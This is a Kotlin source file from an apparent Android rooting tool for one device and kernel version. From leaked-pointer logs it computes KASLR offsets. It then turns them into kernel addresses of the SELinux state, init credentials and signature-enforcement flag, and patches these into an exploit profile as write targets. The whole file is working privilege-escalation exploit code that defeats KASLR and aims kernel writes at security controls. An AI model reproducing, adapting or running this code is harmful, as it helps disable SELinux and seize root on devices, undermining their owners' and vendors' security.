package com.tfyroot.app

import java.nio.ByteBuffer
import java.nio.ByteOrder

/**
 * Pure Kotlin port of the host-side TFY math:
 *  - analyze_x.py  (linear-map KASLR shift X from a census log)
 *  - solve_slide.py (image VA slide S from KREG IPs)
 *  - roll parsing/validation from roll_v_ksu.sh
 *  - GLK1 profile patching from gen_tfy_profile.py (dynamic per-boot fields only)
 */
object TfyEngine {
    const val MODEL = "TFY-LX3"
    const val KERNEL_RELEASE = "4.19.157-perf+"

    private const val LINEAR_BASE = 0xFFFFFFC000000000uL
    private const val LINEAR_HI = 0xFFFFFFFFC0000000uL
    private const val PHYS_OFFSET = 0x80000000uL
    private const val MIN_PAGES = 3
    private const val MIN_VOTES = 2
    private val MAX_X = 1uL shl 40
    private val X_ALIGN = 1uL shl 30

    private const val TEXT_LINK = 0xFFFFFF8008080000uL
    private const val ETEXT_REL = 0x17F0000uL
    private const val S_MIN = 0x1000000000uL
    private const val S_MAX = 0x2FFFE00000uL
    private const val S_STEP = 0x200000uL

    private const val OFF_SELINUX_STATE = 0x3001000uL
    private const val OFF_INIT_CRED = 0x269A750uL
    private const val OFF_SIG_ENFORCE = 0x26A8CE0uL
    private const val KERNEL_PHYS_LOAD = 0x40000000uL
    private const val KERNEL_PHYS_OFFSET = 0x40000000uL

    private val KREG_RE = Regex("ip=([0-9a-fA-F]+)")
    private val HEX_TOKEN = Regex("^[0-9a-fA-F]+$")

    data class CensusResult(val x: ULong, val slide: ULong, val craftFromCensus: ULong)

    data class RollResult(val craft: ULong, val vphys: ULong)

    private fun parseHex(s: String): ULong = java.lang.Long.parseUnsignedLong(s, 16).toULong()

    private fun parseKnownAndPtrs(log: String): Pair<MutableMap<ULong, ULong>, MutableList<ULong>> {
        val known = LinkedHashMap<ULong, ULong>()
        val moved = HashSet<ULong>()
        val ptrs = ArrayList<ULong>()
        for (raw in log.lineSequence()) {
            val line = raw.trim()
            when {
                line.startsWith("# PHYS off=") -> {
                    val off = line.substringAfter("off=").substringBefore(' ').let { parseHex(it) }
                    val phys = line.substringAfter("phys=", "").substringBefore(' ').let {
                        if (it.isNotEmpty() && HEX_TOKEN.matches(it)) parseHex(it) else return@let null
                    } ?: continue
                    known[off] = phys
                }
                line.startsWith("# PHYS-MOVED off=") -> {
                    val off = line.substringAfter("off=").substringBefore(' ').let { parseHex(it) }
                    moved.add(off)
                }
                line.startsWith("# KREG ") -> {
                    for (tokRaw in line.split(Regex("\\s+")).drop(2)) {
                        val tok = if (tokRaw.startsWith("ip=")) tokRaw.removePrefix("ip=") else tokRaw
                        if (!HEX_TOKEN.matches(tok)) continue
                        val v = parseHex(tok)
                        if (v >= LINEAR_BASE && v < LINEAR_HI) ptrs.add(v)
                    }
                }
            }
        }
        for (off in moved) known.remove(off)
        return known to ptrs
    }

    /** analyze_x.py --auto: exact port. Returns null when there is no unique verdict. */
    fun analyzeX(log: String): ULong? {
        val (known, ptrs) = parseKnownAndPtrs(log)
        if (known.isEmpty() || ptrs.isEmpty()) return null
        val votes = HashMap<ULong, HashMap<ULong, Int>>()
        for (v in ptrs) {
            val vpage = v and 0xFFFFFFFFFFFFF000uL
            for ((off, phys) in known) {
                val x = vpage - LINEAR_BASE - (phys - PHYS_OFFSET)
                if (x <= MAX_X && x % X_ALIGN == 0uL) {
                    val perPage = votes.getOrPut(x) { HashMap() }
                    perPage[off] = (perPage[off] ?: 0) + 1
                }
            }
        }
        val alive = votes.entries.filter { (_, perPage) ->
            perPage.values.count { it >= MIN_VOTES } >= MIN_PAGES
        }
        return if (alive.size == 1) alive[0].key else null
    }

    /** solve_slide.py: exact port of the interval-vote solver. Returns null if not unique/valid. */
    fun solveSlide(log: String): ULong? {
        val freq = HashMap<ULong, Int>()
        for (raw in log.lineSequence()) {
            val line = raw.trim()
            if (!line.startsWith("# KREG ")) continue
            val m = KREG_RE.find(line) ?: continue
            val ip = parseHex(m.groupValues[1])
            freq[ip] = (freq[ip] ?: 0) + 1
        }
        val ips = freq.keys
        if (ips.size < 100) return null
        val n = ((S_MAX - S_MIN) / S_STEP).toInt() + 1
        val diff = IntArray(n + 1)
        for (v in ips) {
            // Link text VA is below every runtime text IP; the difference fits signed Long.
            val d = (v - TEXT_LINK).toLong()
            if (d < 0) continue
            val lo = d - ETEXT_REL.toLong() + 1
            val hi = d
            val sMin = S_MIN.toLong()
            val sMax = S_MAX.toLong()
            val step = S_STEP.toLong()
            if (hi < sMin || lo > sMax) continue
            val klo = maxOf(0L, (lo - sMin + step - 1) / step)
            val khi = minOf(n.toLong() - 1, (hi - sMin) / step)
            if (klo <= khi) {
                diff[klo.toInt()] += 1
                diff[khi.toInt() + 1] -= 1
            }
        }
        val counts = IntArray(n)
        var cur = 0
        var best = 0
        for (k in 0 until n) {
            cur += diff[k]
            counts[k] = cur
            if (cur > best) best = cur
        }
        val bestKs = ArrayList<Int>()
        var second = 0
        for (k in 0 until n) {
            val c = counts[k]
            if (c == best) bestKs.add(k) else if (c > second) second = c
        }
        val unique = bestKs.size == 1
        val ok = unique && best >= ips.size - 10 &&
            (best == ips.size || best - second >= maxOf(10, ips.size / 200))
        if (!ok) return null
        return S_MIN + bestKs[0].toULong() * S_STEP
    }

    /** Validates the census phase: unique X and S, plus at least one known page and stable PHYS2. */
    fun analyzeCensus(log: String): CensusResult? {
        var craft: ULong? = null
        var stable = false
        var knownPages = 0
        for (raw in log.lineSequence()) {
            val line = raw.trim()
            if (line.startsWith("# PHYS off=")) {
                knownPages++
                val off = parseHex(line.substringAfter("off=").substringBefore(' '))
                if (off == 0uL && craft == null) {
                    craft = parseHex(line.substringAfter("phys=").substringBefore(' '))
                }
            } else if (line.startsWith("# PHYS2 stable=")) {
                if (line.contains("stable=3/3")) stable = true
            }
        }
        if (knownPages == 0 || !stable) return null
        val c = craft ?: 0uL
        val x = analyzeX(log) ?: return null
        val slide = solveSlide(log) ?: return null
        return CensusResult(x, slide, c)
    }

    /** Parses one roll_v_ksu.sh attempt log. Returns GOOD craft/vphys or null. */
    fun parseRoll(log: String, holderAlive: Boolean): RollResult? {
        var p0: ULong? = null
        var p1: ULong? = null
        var p2: ULong? = null
        var stable = false
        for (raw in log.lineSequence()) {
            val line = raw.trim()
            if (line.startsWith("# PHYS off=")) {
                val off = parseHex(line.substringAfter("off=").substringBefore(' '))
                val phys = parseHex(line.substringAfter("phys=").substringBefore(' '))
                when (off) {
                    0uL -> if (p0 == null) p0 = phys
                    0x1000uL -> if (p1 == null) p1 = phys
                    0x2000uL -> if (p2 == null) p2 = phys
                }
            } else if (line.startsWith("# PHYS2 stable=") && line.contains("stable=3/3")) {
                stable = true
            }
        }
        val a = p0 ?: return null
        val b = p1 ?: return null
        val c = p2 ?: return null
        fun goodV(p: ULong): Boolean = (p and 0xFFFFuL) == 0uL && ((p shr 24) and 1uL) == 1uL
        val candidates = ArrayList<ULong>()
        if (goodV(b)) candidates.add(b)
        if (goodV(c)) candidates.add(c)
        val ok = holderAlive && stable &&
            a >= 0x40000000uL && a < 0x200000000uL && a % 0x1000uL == 0uL &&
            ((a shr 16) and 1uL) == 1uL && a != b && a != c && candidates.isNotEmpty()
        if (!ok) return null
        return RollResult(a, candidates[0])
    }

    fun buildProfile(template: ByteArray, slide: ULong, x: ULong, craft: ULong, vphys: ULong): ByteArray {
        require(craft >= KERNEL_PHYS_LOAD && craft < (1uL shl 33) && craft % 0x1000uL == 0uL) { "craft out of range" }
        require(((craft shr 16) and 1uL) == 1uL) { "craft parity bit is even" }
        val lkh = x - KERNEL_PHYS_LOAD
        val alias = (LINEAR_BASE + lkh + (vphys - KERNEL_PHYS_OFFSET)) and ULong.MAX_VALUE
        require(vphys >= KERNEL_PHYS_LOAD && vphys < (1uL shl 33) && vphys % 0x1000uL == 0uL) { "vphys out of range" }
        require((alias and 0xFFFFuL) == 0uL) { "alias low16 != 0" }
        require(((alias shr 24) and 1uL) == 1uL) { "alias byte3 is even" }
        require(alias >= 0xFFFFFF8000000000uL && alias < 0xFFFFFFFFC0000000uL) { "w1_restore_value_raw outside kernel window" }
        require(slide % 0x200000uL == 0uL && slide >= 0x1000000000uL && slide <= 0x2FFFE00000uL) { "S out of range" }

        val w1Target = (TEXT_LINK + slide + OFF_SELINUX_STATE) and ULong.MAX_VALUE
        val w2Cred = (TEXT_LINK + slide + OFF_INIT_CRED) and ULong.MAX_VALUE
        val postZero = (TEXT_LINK + slide + OFF_SIG_ENFORCE) and ULong.MAX_VALUE
        fun inKernelWindow(v: ULong) = v >= 0xFFFFFF8000000000uL && v < 0xFFFFFFFFC0000000uL
        require(inKernelWindow(w1Target)) { "w1_target_raw outside kernel window" }
        require(inKernelWindow(w2Cred)) { "w2_cred_raw outside kernel window" }
        require(inKernelWindow(postZero)) { "w1_post_zero_target_raw outside kernel window" }

        val values = mapOf(
            "kernel_phys_load" to KERNEL_PHYS_LOAD,
            "kernel_phys_offset" to KERNEL_PHYS_OFFSET,
            "linear_kaslr" to lkh,
            "craft_page_phys" to craft,
            "w1_target_raw" to w1Target,
            "w1_restore_target_raw" to w1Target,
            "w1_restore_value_raw" to alias,
            "w2_cred_raw" to w2Cred,
            "w1_post_zero_target_raw" to postZero,
        )
        return patchKernelSection(template, values)
    }

    private fun patchKernelSection(template: ByteArray, values: Map<String, ULong>): ByteArray {
        require(template.size >= 16) { "template too short" }
        val out = template.copyOf()
        val buf = ByteBuffer.wrap(out).order(ByteOrder.LITTLE_ENDIAN)
        val magic = buf.int.toUInt()
        require(magic == 0x0D000721u) { "invalid GLK1 magic" }
        require(buf.short.toUShort() == 2.toUShort()) { "unsupported GLK1 version" }
        buf.short // frontend
        buf.short // backend
        buf.short // middleware
        val relLen = buf.short.toInt() and 0xFFFF
        buf.short // reserved
        buf.position(buf.position() + relLen)
        val sections = buf.short.toInt() and 0xFFFF
        val found = HashSet<String>()
        repeat(sections) {
            val nameLen = buf.get().toInt() and 0xFF
            val nameBytes = ByteArray(nameLen)
            buf.get(nameBytes)
            val name = String(nameBytes, Charsets.UTF_8)
            val count = buf.int.toUInt().toLong()
            var i = 0L
            while (i < count) {
                val keyLen = buf.get().toInt() and 0xFF
                val keyBytes = ByteArray(keyLen)
                buf.get(keyBytes)
                val key = String(keyBytes, Charsets.UTF_8)
                val valPos = buf.position()
                buf.long // skip
                if (name == "kernel" && values.containsKey(key)) {
                    buf.putLong(valPos, values[key]!!.toLong())
                    found.add(key)
                }
                i++
            }
        }
        val missing = values.keys - found
        require(missing.isEmpty()) { "missing fields in template profile: $missing" }
        return out
    }

    internal fun readSections(profile: ByteArray): Map<String, Map<String, ULong>>? = runCatching {
        val buf = ByteBuffer.wrap(profile).order(ByteOrder.LITTLE_ENDIAN)
        if (buf.int.toUInt() != 0x0D000721u) return null
        if (buf.short.toUShort() != 2.toUShort()) return null
        buf.short // frontend
        buf.short // backend
        val route = buf.short.toUShort()
        if (route != 2.toUShort()) return null
        val relLen = buf.short.toInt() and 0xFFFF
        buf.short // reserved
        val rel = ByteArray(relLen); buf.get(rel)
        if (String(rel, Charsets.UTF_8) != "4.19.157-perf+") return null
        val sections = buf.short.toInt() and 0xFFFF
        val out = LinkedHashMap<String, LinkedHashMap<String, ULong>>()
        repeat(sections) {
            val nameLen = buf.get().toInt() and 0xFF
            val nameBytes = ByteArray(nameLen); buf.get(nameBytes)
            val section = out.getOrPut(String(nameBytes, Charsets.UTF_8)) { LinkedHashMap() }
            val count = buf.int.toUInt().toLong()
            var i = 0L
            while (i < count) {
                val keyLen = buf.get().toInt() and 0xFF
                val keyBytes = ByteArray(keyLen); buf.get(keyBytes)
                val v = buf.long.toULong()
                section[String(keyBytes, Charsets.UTF_8)] = v
                i++
            }
        }
        out
    }.getOrNull()

    internal fun readKernelU64(profile: ByteArray, key: String): ULong? =
        readSections(profile)?.get("kernel")?.get(key)

    /** Equivalent to parse_check_w2va.cpp (12 static + dynamic checks). */
    fun validateProfile(profile: ByteArray, expectedW1: ULong, expectedW2: ULong): Boolean {
        val s = readSections(profile) ?: return false
        val kernel = s["kernel"] ?: return false
        val offset = s["offset"] ?: return false
        fun ok(cond: Boolean) = cond
        val checks = listOf(
            ok(offset["selinux_enforcing"] == 0x3001001uL),
            ok(kernel["linear_kaslr"] != null),
            ok(kernel["craft_page_phys"] != null),
            ok(kernel["kernel_phys_offset"] == 0x40000000uL),
            ok(kernel["w1_target_raw"] == expectedW1),
            ok(kernel["w2_cred_raw"] == expectedW2),
            ok(kernel["w1_leaf_zero"] == null || kernel["w1_leaf_zero"] == 0uL),
            ok(kernel["w1_restore_target_raw"] == expectedW1),
            ok(kernel["w1_restore_value_raw"]?.let { it != 0uL && ((it shr 24) and 0xFFuL) != 0uL && (it and 0xFFFFuL) == 0uL } == true),
            ok(kernel["w1_caps_clear_target_raw"] == null || kernel["w1_caps_clear_target_raw"] == expectedW1 + 4uL),
            ok(kernel["craft_page_phys"]!! >= (kernel["kernel_phys_load"] ?: return false)),
            ok(s.containsKey("route.select_stack")),
        )
        return checks.all { it }
    }
}
